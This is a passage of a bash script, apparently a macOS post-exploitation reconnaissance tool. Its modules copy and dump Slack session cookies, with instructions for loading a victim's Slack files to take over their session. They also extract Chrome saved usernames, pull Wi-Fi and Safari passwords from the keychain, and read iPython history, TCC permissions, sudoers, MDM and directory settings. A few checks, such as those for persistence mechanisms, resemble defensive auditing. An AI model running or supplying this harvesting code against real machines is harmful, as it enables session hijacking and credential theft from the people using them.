            cat "$slack_workspaces" | tr ',' '\n' | while read -r item; do
                # Extract team names
                if [[ "$item" == *"team_name"* ]]; then
                    log_to_file "$module" "${CYAN}==>${NC} $item"
                fi
                
                # Extract team URLs
                if [[ "$item" == *"team_url"* ]]; then
                    log_to_file "$module" "${CYAN}==>${NC} $item"
                fi
                
                # Extract name fields without underscores
                if [[ "$item" == *"name"* && "$item" != *"_name"* ]]; then
                    # Handle case where name is at the start of a structure
                    if [[ "$item" == *"{"* ]]; then
                        modified_item="${item#*\{}"
                        log_to_file "$module" "$modified_item"
                    else
                        log_to_file "$module" "$item"
                    fi
                fi
                
                # Extract unread counts
                if [[ "$item" == *"unreads"* ]]; then
                    log_to_file "$module" "${CYAN}==>${NC} $item"
                fi
            done
            found_slack_data=true
        else
            log_to_file "$module" "${RED}[-] No slack-workspaces file found${NC}"
        fi
        
        # 3. Extract Slack Cookies
        if [[ -f "$cookies_db" ]]; then
            log_to_file "$module" ""
            log_to_file "$module" "${YELLOW}-->Found Slack Cookies Database${NC}"
            log_to_file "$module" "${YELLOW}---->Cookies found:${NC}"
            
            # Create temporary copy to avoid lock issues
            local temp_db="/tmp/slack_cookies_$$"
            safe_copy "$cookies_db" "$temp_db" 2>/dev/null
            
            if [[ $? -eq 0 ]]; then
                # Extract cookies
                log_to_file "$module" "Format: host_key ${CYAN}||${NC} name ${CYAN}||${NC} value"
                sqlite3 "$temp_db" "SELECT datetime(creation_utc, 'unixepoch') as creation, host_key, name, value FROM cookies ORDER BY creation;" 2>/dev/null | \
                while IFS='|' read -r creation host name value; do
                    log_to_file "$module" "$host ${CYAN}||${NC} $name ${CYAN}||${NC} $value"
                done
                
                # Clean up temporary file
                rm -f "$temp_db"
                found_slack_data=true
            else
                log_to_file "$module" "${RED}[-] Could not access Slack Cookies database${NC}"
                log_to_file "$module" "${YELLOW}[*] This may be due to database being locked or permissions${NC}"
            fi
        else
            log_to_file "$module" "${RED}[-] No Slack Cookies database found${NC}"
        fi
        
        # Add instructions for using extracted Slack data
        log_to_file "$module" "${CYAN}+++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++${NC}"
        log_to_file "$module" "Steps to load the Slack files found:"
        log_to_file "$module" "1. Install a new instance of Slack (but don't sign in to anything)"
        log_to_file "$module" "2. Close Slack and replace the automatically created Slack/storage/slack-workspaces and Slack/Cookies files with the two you downloaded from the victim"
        log_to_file "$module" "3. Start Slack"
        log_to_file "$module" "${CYAN}+++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++${NC}"
        
    else
        log_to_file "$module" "${RED}[-] Slack not installed on this system${NC}"
    fi

    if ! $found_slack_data; then
        log_to_file "$module" "${YELLOW}[-] No Slack data found${NC}"
    fi

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_persistence() {
    local module="persistence"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Detecting Persistence Mechanisms:${NC}"

    found_persistence=false

    # **User LaunchAgents**
    user_agents="$HOME/Library/LaunchAgents"
    if [[ -d "$user_agents" ]]; then
        log_to_file "$module" "\n${GREEN}[+] User LaunchAgents Found:${NC}"
        ls -l "$user_agents" | while read -r line; do
            log_to_file "$module" "$line"
        done
        found_persistence=true
    else
        log_to_file "$module" "${RED}[-] No User LaunchAgents found.${NC}"
    fi

    #  **System LaunchDaemons**
    system_daemons="/Library/LaunchDaemons"
    if [[ -d "$system_daemons" ]]; then
        log_to_file "$module" "\n${GREEN}[+] System LaunchDaemons Found:${NC}"
        ls -l "$system_daemons" | while read -r line; do
            log_to_file "$module" "$line"
        done
        found_persistence=true
    else
        log_to_file "$module" "${RED}[-] No System LaunchDaemons found.${NC}"
    fi

    # **System LaunchAgents**
    system_agents="/Library/LaunchAgents"
    if [[ -d "$system_agents" ]]; then
        log_to_file "$module" "\n${GREEN}[+] System LaunchAgents Found:${NC}"
        ls -l "$system_agents" | while read -r line; do
            log_to_file "$module" "$line"
        done
        found_persistence=true
    else
        log_to_file "$module" "${RED}[-] No System LaunchAgents found.${NC}"
    fi

    #  **Login Items**
    login_items="$HOME/Library/Preferences/com.apple.loginitems.plist"
    if [[ -f "$login_items" ]]; then
        log_to_file "$module" "\n${GREEN}[+] Login Items Found:${NC}"
        plutil -p "$login_items" | while read -r line; do
            log_to_file "$module" "$line"
        done
        found_persistence=true
    else
        log_to_file "$module" "${RED}[-] No login items found.${NC}"
    fi

    #  **Startup Items**
    startup_items="/Library/StartupItems"
    if [[ -d "$startup_items" ]]; then
        log_to_file "$module" "\n${GREEN}[+] Startup Items Found:${NC}"
        ls -l "$startup_items" | while read -r line; do
            log_to_file "$module" "$line"
        done
        found_persistence=true
    else
        log_to_file "$module" "${RED}[-] No startup items found.${NC}"
    fi

    # Managed Preferences
    managed_prefs="/Library/Managed Preferences"
    if [[ -d "$managed_prefs" ]]; then
        log_to_file "$module" "\n${GREEN}[+] Managed Preferences Found:${NC}"
        ls -l "$managed_prefs" | while read -r line; do
            log_to_file "$module" "$line"
        done
        found_persistence=true
    else
        log_to_file "$module" "${RED}[-] No Managed Preferences found.${NC}"
    fi

    #  **User Cron Jobs**
    log_to_file "$module" "\n${GREEN}[+] Checking User Cron Jobs...${NC}"
    user_cron=$(crontab -l 2>/dev/null)
    if [[ -n "$user_cron" ]]; then
        log_to_file "$module" "${GREEN}[+] User Cron Jobs:${NC}"
        log_to_file "$module" "$user_cron"
        found_persistence=true
    else
        log_to_file "$module" "${RED}[-] No user cron jobs found.${NC}"
    fi

    # 7️⃣ **System-Wide Cron Jobs**
    if [[ -f "/etc/crontab" ]]; then
        log_to_file "$module" "\n${GREEN}[+] System-Wide Cron Jobs Found:${NC}"
        cat "/etc/crontab" | while read -r line; do
            log_to_file "$module" "$line"
        done
        found_persistence=true
    else
        log_to_file "$module" "${RED}[-] No system-wide cron jobs found.${NC}"
    fi

    #  **Periodic Tasks**
    periodic_dirs=("/etc/periodic/daily" "/etc/periodic/weekly" "/etc/periodic/monthly")
    for dir in "${periodic_dirs[@]}"; do
        if [[ -d "$dir" ]]; then
            log_to_file "$module" "\n${GREEN}[+] Periodic tasks found in $dir:${NC}"
            ls -l "$dir" | while read -r line; do
                log_to_file "$module" "$line"
            done
            found_persistence=true
        fi
    done

    #  **Hidden Startup Executables**
    hidden_dirs=("/private/var/tmp/" "/Users/Shared/")
    for dir in "${hidden_dirs[@]}"; do
        if [[ -d "$dir" ]]; then
            hidden_files=$(find "$dir" -type f -perm -111 2>/dev/null)
            if [[ -n "$hidden_files" ]]; then
                log_to_file "$module" "\n${GREEN}[+] Suspicious Hidden Executables Found in $dir:${NC}"
                echo "$hidden_files" | while read -r line; do
                    log_to_file "$module" "$line"
                done
                found_persistence=true
            fi
        fi
    done

    if ! $found_persistence; then
        log_to_file "$module" "${YELLOW}[-] No persistence mechanisms found.${NC}"
    fi

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_chrome_usernames() {
    local module="chrome_usernames"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Chrome Saved Usernames:${NC}"

    local login_data="$HOME/Library/Application Support/Google/Chrome/Default/Login Data"
    local temp_db="/tmp/chrome_login_data_$$"  # Create a temporary copy to avoid database lock issues
    
    if [[ -f "$login_data" ]]; then
        log_to_file "$module" "${GREEN}[+] Chrome Login Data Found${NC}"
        log_to_file "$module" "${YELLOW}[*] Attempting to extract username information...${NC}"
        
        # Create a copy of the database to avoid lock issues if Chrome is running
        safe_copy "$login_data" "$temp_db" 2>/dev/null
        
        if [[ $? -eq 0 ]]; then
            log_to_file "$module" "${GREEN}[+] Format: origin_domain || username_value${NC}"
            
            # Query to extract usernames
            sqlite3 "$temp_db" "SELECT origin_url, username_value FROM logins WHERE username_value != '';" 2>/dev/null | \
            while IFS='|' read -r url username; do
                log_to_file "$module" "${url} ${CYAN}||${NC} ${username}"
            done
            
            # Also try the older schema if the above query returns no results
            if [[ $? -ne 0 ]]; then
                log_to_file "$module" "${YELLOW}[*] Trying alternative database schema...${NC}"
                sqlite3 "$temp_db" "SELECT origin_domain, username_value FROM stats WHERE username_value != '';" 2>/dev/null | \
                while IFS='|' read -r domain username; do
                    log_to_file "$module" "${domain} ${CYAN}||${NC} ${username}"
                done
            fi
            
            # Clean up the temporary file
            rm -f "$temp_db"
        else
            log_to_file "$module" "${RED}[-] Error creating temporary copy of Login Data database.${NC}"
            log_to_file "$module" "${YELLOW}[*] This might be due to permission issues or the database being in use.${NC}"
            log_to_file "$module" "${YELLOW}[*] Tip: You can manually copy the Login Data file elsewhere and analyze it separately.${NC}"
        fi
    else
        log_to_file "$module" "${RED}[-] Chrome Login Data not found.${NC}"
        
        # Check for alternative profiles
        local chrome_dir="$HOME/Library/Application Support/Google/Chrome"
        if [[ -d "$chrome_dir" ]]; then
            log_to_file "$module" "${YELLOW}[*] Checking for alternative Chrome profiles...${NC}"
            for profile in "$chrome_dir"/Profile*; do
                if [[ -d "$profile" && -f "$profile/Login Data" ]]; then
                    log_to_file "$module" "${GREEN}[+] Found Login Data in profile: ${profile##*/}${NC}"
                    log_to_file "$module" "${YELLOW}[*] Run the tool with specific profile path to extract data.${NC}"
                fi
            done
        fi
    fi

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_universal_access_auth() {
    local module="universal_access_auth"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Universal Access Authorization Check:${NC}"
    log_to_file "$module" "${YELLOW}Note: 1=allowed, 2=denied${NC}"

    local username=$(whoami)
    local universal_access_plist="/Users/$username/Library/Preferences/com.apple.universalaccessAuthWarning.plist"
    
    if [[ -f "$universal_access_plist" ]]; then
        log_to_file "$module" "${GREEN}[+] Universal Access Authorization plist found${NC}"
        
        # Use defaults command to read the plist more reliably
        log_to_file "$module" "${GREEN}[+] Application authorization status:${NC}"
        
        # Start output formatting
        log_to_file "$module" "{"
        
        # Read the plist with defaults command
        defaults read "$universal_access_plist" | grep -v "{" | grep -v "}" | while read -r line; do
            # Clean up the line
            cleaned_line=$(echo "$line" | sed 's/^ *"\(.*\)" = \(.*\);$/\1 => \2/')
            
            # Display with appropriate formatting
            log_to_file "$module" "    $cleaned_line"
        done
        
        # End output formatting
        log_to_file "$module" "}"
    else
        log_to_file "$module" "${RED}[-] Universal Access Authorization plist not found${NC}"
        log_to_file "$module" "${YELLOW}[*] This likely means no applications have requested accessibility permissions yet${NC}"
    fi

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_jupyter_history() {
    local module="jupyter_history"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Jupyter/iPython History Check:${NC}"

    local username=$(whoami)
    local ipython_history="$HOME/.ipython/profile_default/history.sqlite"
    
    if [[ -f "$ipython_history" ]]; then
        log_to_file "$module" "${GREEN}[+] iPython history database found${NC}"
        log_to_file "$module" "${GREEN}[+] Results of previously executed iPython commands:${NC}"
        
        # Create a temporary copy of the database to avoid lock issues
        local temp_db="/tmp/ipython_history_$$"
        safe_copy "$ipython_history" "$temp_db" 2>/dev/null
        
        if [[ $? -eq 0 ]]; then
            # Query to extract command history
            sqlite3 "$temp_db" "SELECT session, line, source, source_raw FROM history ORDER BY session DESC, line ASC LIMIT 100;" 2>/dev/null | \
            while IFS='|' read -r session line source source_raw; do
                log_to_file "$module" "session: ${CYAN}$session${NC} | line: ${CYAN}$line${NC} | source text: ${GREEN}$source${NC} | source_raw text: ${YELLOW}$source_raw${NC}"
            done
            
            # Clean up the temporary file
            rm -f "$temp_db"
        else
            log_to_file "$module" "${RED}[-] Error creating temporary copy of iPython history database.${NC}"
            log_to_file "$module" "${YELLOW}[*] This might be due to permission issues or the database being in use.${NC}"
            log_to_file "$module" "${YELLOW}[*] Try manually copying the database file for analysis:${NC}"
            log_to_file "$module" "${YELLOW}    safe_copy $ipython_history /tmp/ipython_history && sqlite3 /tmp/ipython_history 'SELECT * FROM history;'${NC}"
        fi
    else
        log_to_file "$module" "${RED}[-] iPython history database not found at $ipython_history${NC}"
        
        # Check for alternative ipython locations
        log_to_file "$module" "${YELLOW}[*] Checking for alternative iPython locations...${NC}"
        
        # Check Jupyter locations
        local jupyter_locations=(
            "$HOME/.jupyter"
            "$HOME/Library/Jupyter"
            "$HOME/anaconda3/var/jupyter"
        )
        
        local found=false
        for location in "${jupyter_locations[@]}"; do
            if [[ -d "$location" ]]; then
                log_to_file "$module" "${GREEN}[+] Found Jupyter directory: $location${NC}"
                found=true
                
                # Look for history files
                find "$location" -name "history.sqlite" 2>/dev/null | while read -r file; do
                    log_to_file "$module" "${GREEN}[+] Found history database: $file${NC}"
                    log_to_file "$module" "${YELLOW}[*] Run the tool with a specific path to extract data.${NC}"
                done
            fi
        done
        
        if ! $found; then
            log_to_file "$module" "${RED}[-] No Jupyter/iPython installations found.${NC}"
        fi
    fi

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_keychain() {
    local module="keychain"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Keychain Information:${NC}"
    
    # List keychains without accessing contents (no password prompts)
    log_to_file "$module" "${GREEN}[+] Available keychains:${NC}"
    security list-keychains 2>/dev/null | sed 's/"//g' | while read -r keychain; do
        log_to_file "$module" "  $keychain"
    done
    
    # Since this can prompt for passwords, just provide information
    log_to_file "$module" "${YELLOW}[*] Note: Full keychain extraction may require user approval${NC}"
    log_to_file "$module" "${YELLOW}[*] To extract keychain items manually, use:${NC}"
    log_to_file "$module" "${YELLOW}    security find-generic-password -ga \"account_name\"${NC}"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_adv_domain_mdm() {
    local module="adv_domain_mdm"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Advanced Domain & MDM Checks:${NC}"
    
    # Check for Active Directory binding details
    log_to_file "$module" "${GREEN}[+] Checking detailed Active Directory binding...${NC}"
    dscl localhost -list /Active\ Directory 2>/dev/null
    
    if [[ $? -eq 0 ]]; then
        log_to_file "$module" "${GREEN}[+] Active Directory binding found. Extracting details:${NC}"
        dscl localhost -read /Active\ Directory/All\ Domains 2>/dev/null | while read -r line; do
            log_to_file "$module" "  $line"
        done
        
        # Check for forest and domain information
        dscl /Active\ Directory -read / ForestNames 2>/dev/null | while read -r line; do
            log_to_file "$module" "  ForestNames: $line"
        done
    else
        log_to_file "$module" "${RED}[-] No direct Active Directory binding found.${NC}"
        
        # Check for alternative AD auth solutions
        if [[ -e "/Applications/NoMAD.app" ]]; then
            log_to_file "$module" "${GREEN}[+] NoMAD found - Host is likely using AD authentication${NC}"
            defaults read com.trusourcelabs.NoMAD 2>/dev/null | grep -E "ADDomain|DomainController|LDAPServers" | while read -r line; do
                log_to_file "$module" "  $line"
            done
        fi
        
        if [[ -e "/Applications/Jamf Connect.app" ]]; then
            log_to_file "$module" "${GREEN}[+] Jamf Connect found - Host is likely using AD or cloud authentication${NC}"
            defaults read com.jamf.connect 2>/dev/null | grep -E "Domain|LDAP|Azure" | while read -r line; do
                log_to_file "$module" "  $line"
            done
        fi
    fi
    
    # Check for MDM enrollment
    log_to_file "$module" "\n${GREEN}[+] Checking for MDM enrollment...${NC}"
    
    # Check for profiles command
    if command -v profiles &>/dev/null; then
        profiles status -type enrollment 2>&1 | while read -r line; do
            log_to_file "$module" "  $line"
        done
        
        log_to_file "$module" "\n${GREEN}[+] Installed configuration profiles:${NC}"
        profiles -L 2>/dev/null | while read -r line; do
            log_to_file "$module" "  $line"
        done
    else
        log_to_file "$module" "${RED}[-] 'profiles' command not available - limited MDM info available${NC}"
    fi
    
    # Check for specific MDM vendors
    log_to_file "$module" "\n${GREEN}[+] Checking for specific MDM solutions...${NC}"
    
    # Jamf
    if [[ -d "/Library/Application Support/JAMF" || -f "/usr/local/jamf/bin/jamf" ]]; then
        log_to_file "$module" "${GREEN}[+] Jamf MDM detected${NC}"
        jamf_binary="/usr/local/jamf/bin/jamf"
        if [[ -f "$jamf_binary" ]]; then
            log_to_file "$module" "  Jamf binary: $jamf_binary"
            "$jamf_binary" checkJSSConnection 2>/dev/null | while read -r line; do
                log_to_file "$module" "  $line"
            done
        fi
    fi
    
    # Microsoft Intune
    if [[ -d "/Library/Intune" || -e "/Library/Application Support/Microsoft/IntuneMAMSync" ]]; then
        log_to_file "$module" "${GREEN}[+] Microsoft Intune MDM detected${NC}"
        if [[ -f "/Library/Intune/Microsoft Intune Agent.app/Contents/Info.plist" ]]; then
            defaults read "/Library/Intune/Microsoft Intune Agent.app/Contents/Info.plist" CFBundleVersion | while read -r line; do
                log_to_file "$module" "  Intune Agent Version: $line"
            done
        fi
    fi
    
    # VMware Workspace ONE
    if [[ -d "/Library/Application Support/AirWatch" || -e "/Library/Application Support/VMware/MdmClient" ]]; then
        log_to_file "$module" "${GREEN}[+] VMware Workspace ONE (AirWatch) MDM detected${NC}"
        if [[ -f "/Library/Application Support/AirWatch/Data/CustomAttributes.plist" ]]; then
            defaults read "/Library/Application Support/AirWatch/Data/CustomAttributes.plist" | while read -r line; do
                log_to_file "$module" "  $line"
            done
        fi
    fi
    
    # Check for MDM-imposed restrictions
    log_to_file "$module" "\n${GREEN}[+] Checking for MDM-imposed restrictions...${NC}"
    
    # Try to read all managed preferences
    if [[ -d "/Library/Managed Preferences" ]]; then
        log_to_file "$module" "  MDM-managed preferences found:"
        find "/Library/Managed Preferences" -type f -name "*.plist" | while read -r plist_file; do
            log_to_file "$module" "  File: $plist_file"
            plutil -p "$plist_file" 2>/dev/null | grep -E "DisableAddingUsers|allowAdministration|PayloadType" | while read -r line; do
                log_to_file "$module" "    $line"
            done
        done
    else
        log_to_file "$module" "${RED}[-] No MDM-managed preferences directory found${NC}"
    fi
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_tcc_permissions() {
    local module="tcc_permissions"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Detailed TCC Permissions Check:${NC}"
    
    # Define TCC databases to check
    local tcc_dbs=(
        "$HOME/Library/Application Support/com.apple.TCC/TCC.db"
    )
    
    # Define TCC services and their meanings
    log_to_file "$module" "${GREEN}[+] TCC Services Legend:${NC}"
    log_to_file "$module" "  kTCCServiceAddressBook - Contacts access"
    log_to_file "$module" "  kTCCServiceCalendar - Calendar access"
    log_to_file "$module" "  kTCCServiceReminders - Reminders access"
    log_to_file "$module" "  kTCCServicePhotos - Photos access"
    log_to_file "$module" "  kTCCServiceCamera - Camera access"
    log_to_file "$module" "  kTCCServiceMicrophone - Microphone access"
    log_to_file "$module" "  kTCCServiceMediaLibrary - Music/Media Library access"
    log_to_file "$module" "  kTCCServiceScreenCapture - Screen recording access"
    log_to_file "$module" "  kTCCServiceAccessibility - Accessibility/Automation access"
    log_to_file "$module" "  kTCCServicePostEvent - Input monitoring access"
    log_to_file "$module" "  kTCCServiceLocation - Location services access"
    log_to_file "$module" "  kTCCServiceSystemPolicyAllFiles - Full Disk Access"
    log_to_file "$module" "  kTCCServiceSystemPolicyDesktopFolder - Desktop Folder access"
    log_to_file "$module" "  kTCCServiceSystemPolicyDocumentsFolder - Documents Folder access"
    log_to_file "$module" "  kTCCServiceSystemPolicyDownloadsFolder - Downloads Folder access"
    log_to_file "$module" ""
    
    # Skip the system-wide TCC database which would require sudo
    log_to_file "$module" "${YELLOW}[*] Skipping system-wide TCC database to avoid password prompts${NC}"
    log_to_file "$module" "${YELLOW}[*] Only checking user TCC database${NC}"
    
    for db in "${tcc_dbs[@]}"; do
        if [[ -f "$db" ]]; then
            db_name=$(basename "$(dirname "$db")")
            log_to_file "$module" "${GREEN}[+] Examining TCC database: $db${NC}"
            
            # Create a temporary copy to avoid lock issues
            local temp_db="/tmp/tcc_db_$$"
            safe_copy "$db" "$temp_db" 2>/dev/null
            
            if [[ $? -eq 0 ]]; then
                # Query the TCC database for permissions
                log_to_file "$module" "${GREEN}[+] App permissions found:${NC}"
                log_to_file "$module" "  Format: Service | App | Allowed (0=denied, 1=allowed) | Prompt Count"
                
                sqlite3 "$temp_db" "SELECT service, client, allowed, prompt_count FROM access ORDER BY client;" 2>/dev/null | while IFS='|' read -r service client allowed prompt_count; do
                    if [[ -n "$service" && -n "$client" ]]; then
                        # Format allowed status for readability
                        allowed_status="Denied"
                        if [[ "$allowed" == "1" ]]; then
                            allowed_status="Allowed"
                        fi
                        
                        log_to_file "$module" "  ${CYAN}$service${NC} | $client | ${allowed_status} | Prompted ${prompt_count} times"
                    fi
                done
                
                # Clean up temporary file
                rm -f "$temp_db"
            else
                log_to_file "$module" "${RED}[-] Could not access $db. It may be locked or require elevated permissions.${NC}"
            fi
        else
            log_to_file "$module" "${RED}[-] TCC database not found: $db${NC}"
        fi
    done
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_icloud_apple_id() {
    local module="icloud_apple_id"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> iCloud & Apple ID Information:${NC}"
    
    # Check for iCloud accounts
    log_to_file "$module" "${GREEN}[+] Checking for iCloud accounts...${NC}"
    
    if [[ -f "$HOME/Library/Preferences/MobileMeAccounts.plist" ]]; then
        log_to_file "$module" "${GREEN}[+] iCloud configuration found${NC}"
        
        # Read iCloud account information
        defaults read MobileMeAccounts 2>/dev/null | grep -E "AccountID|DisplayName|LoggedIn|Alias" | while read -r line; do
            # Remove any email addresses for privacy
            sanitized_line=$(echo "$line" | sed -E 's/[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}/[REDACTED_EMAIL]/g')
            log_to_file "$module" "  $sanitized_line"
        done
    else
        log_to_file "$module" "${RED}[-] No iCloud accounts found${NC}"
    fi
    
    # Check for Find My Mac status
    log_to_file "$module" "\n${GREEN}[+] Checking Find My Mac status...${NC}"
    
    fmm_status=$(defaults read /Library/Preferences/com.apple.FindMyMac.plist FMMEnabled 2>/dev/null)
    if [[ -n "$fmm_status" ]]; then
        if [[ "$fmm_status" == "1" ]]; then
            log_to_file "$module" "${GREEN}[+] Find My Mac is ENABLED${NC}"
        else
            log_to_file "$module" "${RED}[-] Find My Mac is DISABLED${NC}"
        fi
    else
        log_to_file "$module" "${RED}[-] Find My Mac status unknown${NC}"
    fi
    
    # Check for iCloud Drive
    log_to_file "$module" "\n${GREEN}[+] Checking iCloud Drive status...${NC}"
    
    if [[ -d "$HOME/Library/Mobile Documents/com~apple~CloudDocs" ]]; then
        log_to_file "$module" "${GREEN}[+] iCloud Drive is configured${NC}"
        
        # Check iCloud Drive usage
        icloud_size=$(du -sh "$HOME/Library/Mobile Documents/com~apple~CloudDocs" 2>/dev/null | awk '{print $1}')
        if [[ -n "$icloud_size" ]]; then
            log_to_file "$module" "  Local iCloud Drive size: $icloud_size"
        fi
    else
        log_to_file "$module" "${RED}[-] iCloud Drive not configured${NC}"
    fi
    
    # Check for iCloud Keychain
    log_to_file "$module" "\n${GREEN}[+] Checking iCloud Keychain status...${NC}"
    
    keychain_status=$(security list-keychains 2>/dev/null | grep -i icloud)
    if [[ -n "$keychain_status" ]]; then
        log_to_file "$module" "${GREEN}[+] iCloud Keychain is active${NC}"
    else
        log_to_file "$module" "${RED}[-] iCloud Keychain not found${NC}"
    fi
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_usb_devices() {
    local module="usb_devices"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> USB & External Devices Check:${NC}"
    
    # Check currently connected USB devices
    log_to_file "$module" "${GREEN}[+] Currently connected USB devices:${NC}"
    system_profiler SPUSBDataType 2>/dev/null | grep -v "Apple Inc." | grep -E "Manufacturer|Product|Serial Number|Vendor ID|Location ID" | while read -r line; do
        log_to_file "$module" "  $line"
    done
    
    # Alternative check with IORegistry
    log_to_file "$module" "\n${GREEN}[+] USB device details from IORegistry:${NC}"
    ioreg -p IOUSB -l 2>/dev/null | grep -E "@|Manufacturer|USB Serial Number|USB Vendor Name|idProduct|idVendor" | while read -r line; do
        log_to_file "$module" "  $line"
    done
    
    # Check for volume mount history
    log_to_file "$module" "\n${GREEN}[+] Volume mount history:${NC}"
    
    if [[ -f "/var/log/system.log" ]]; then
        grep -i "mounted" /var/log/system.log | tail -n 20 | while read -r line; do
            log_to_file "$module" "  $line"
        done
    elif [[ -f "/var/log/install.log" ]]; then
        grep -i "mounted" /var/log/install.log | tail -n 20 | while read -r line; do
            log_to_file "$module" "  $line"
        done
    else
        log_to_file "$module" "${RED}[-] System logs not accessible${NC}"
    fi
    
    # Check currently mounted volumes
    log_to_file "$module" "\n${GREEN}[+] Currently mounted volumes:${NC}"
    mount | grep -E "/Volumes|/dev/disk" | while read -r line; do
        log_to_file "$module" "  $line"
    done
    
    # Check disk information
    log_to_file "$module" "\n${GREEN}[+] Disk information:${NC}"
    diskutil list | while read -r line; do
        log_to_file "$module" "  $line"
    done
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_adv_persistence() {
    local module="adv_persistence"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Advanced Persistence Mechanisms Check:${NC}"
    
    # Check for less common persistence locations
    
    # 1. Check /usr/local/bin for suspicious binaries
    log_to_file "$module" "${GREEN}[+] Checking /usr/local/bin for suspicious binaries...${NC}"
    if [[ -d "/usr/local/bin" ]]; then
        ls -la /usr/local/bin | grep -v "root" | grep -E "^-.{8}(s|x)" | while read -r line; do
            log_to_file "$module" "  $line"
        done
    fi
    
    # 2. Check for hidden executables in /tmp
    log_to_file "$module" "\n${GREEN}[+] Checking for hidden executables in temporary directories...${NC}"
    find /tmp /var/tmp -type f -perm -111 -name ".*" 2>/dev/null | while read -r file; do
        log_to_file "$module" "  ${RED}[!] Hidden executable:${NC} $file"
        file_info=$(file "$file" 2>/dev/null)
        if [[ -n "$file_info" ]]; then
            log_to_file "$module" "    $file_info"
        fi
    done
    
    # 3. Check for scheduled tasks in system logs
    log_to_file "$module" "\n${GREEN}[+] Checking for scheduled scripts in system logs...${NC}"
    grep -i "run script" /var/log/system.log 2>/dev/null | tail -n 20 | while read -r line; do
        log_to_file "$module" "  $line"
    done
    
    # 4. Check for login/logout hooks
    log_to_file "$module" "\n${GREEN}[+] Checking for login/logout hooks...${NC}"
    defaults read com.apple.loginwindow LoginHook 2>/dev/null
    defaults read com.apple.loginwindow LogoutHook 2>/dev/null
    
    # 5. Check for at jobs
    log_to_file "$module" "\n${GREEN}[+] Checking for 'at' jobs...${NC}"
    at -l 2>/dev/null | while read -r line; do
        log_to_file "$module" "  $line"
    done
    
    # 6. Check for periodic scripts
    log_to_file "$module" "\n${GREEN}[+] Checking for custom periodic scripts...${NC}"
    for dir in /etc/periodic/{daily,weekly,monthly}; do
        if [[ -d "$dir" ]]; then
            log_to_file "$module" "  Scripts in $dir:"
            ls -la "$dir" | while read -r line; do
                log_to_file "$module" "    $line"
            done
        fi
    done
    
    # 7. Check for SSH authorized keys
    log_to_file "$module" "\n${GREEN}[+] Checking for SSH authorized keys...${NC}"
    if [[ -f "$HOME/.ssh/authorized_keys" ]]; then
        log_to_file "$module" "  ${RED}[!] Found authorized_keys file${NC}"
        wc -l "$HOME/.ssh/authorized_keys" | while read -r line; do
            log_to_file "$module" "    $line lines in authorized_keys"
        done
    fi
    
    # 8. Check for login items in all user accounts
    log_to_file "$module" "\n${GREEN}[+] Checking for login items across all user accounts...${NC}"
    for user_dir in /Users/*; do
        username=$(basename "$user_dir")
        login_items="$user_dir/Library/Preferences/com.apple.loginitems.plist"
        
        if [[ -f "$login_items" ]]; then
            log_to_file "$module" "  Login items for user $username:"
            plutil -p "$login_items" 2>/dev/null | while read -r line; do
                log_to_file "$module" "    $line"
            done
        fi
    done
    
    # 9. Check for modified system binaries
    log_to_file "$module" "\n${GREEN}[+] Checking for potentially modified system binaries...${NC}"
    for bin in /bin/ls /bin/ps /usr/bin/login /bin/bash; do
        if [[ -f "$bin" ]]; then
            expected_hash=$(shasum -a 256 "$bin" | awk '{print $1}')
            file_info=$(file "$bin" 2>/dev/null)
            log_to_file "$module" "  $bin: $file_info"
            log_to_file "$module" "    SHA256: $expected_hash"
        fi
    done
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_sudo_users() {
    local module="sudo_users"
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Checking for Users with sudo Access:${NC}"

    if [[ -f "/etc/sudoers" ]]; then
        log_to_file "$module" "${GREEN}[+] /etc/sudoers Content:${NC}"
        cat /etc/sudoers | grep -E -v '^#' | grep -v '^$' | while read -r line; do
            log_to_file "$module" "$line"
        done
    else
        log_to_file "$module" "${RED}[-] /etc/sudoers not found.${NC}"
    fi

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_keychain_credentials() {
    local module="keychain_credentials"
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Extracting Keychain Credentials:${NC}"

    # Extract Wi-Fi Passwords
    log_to_file "$module" "${GREEN}[+] Extracting Wi-Fi passwords...${NC}"
    security find-generic-password -ga "Wi-Fi" 2>/dev/null | while read -r line; do
        log_to_file "$module" "$line"
    done

    # Extract Safari Saved Logins
    log_to_file "$module" "${GREEN}[+] Extracting Safari saved logins...${NC}"
    security find-internet-password -ga "Safari" 2>/dev/null | while read -r line; do
        log_to_file "$module" "$line"
    done

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_sip_status() {
    local module="sip_status"
    log_to_file "$module" "${YELLOW}##########################################${NC}"
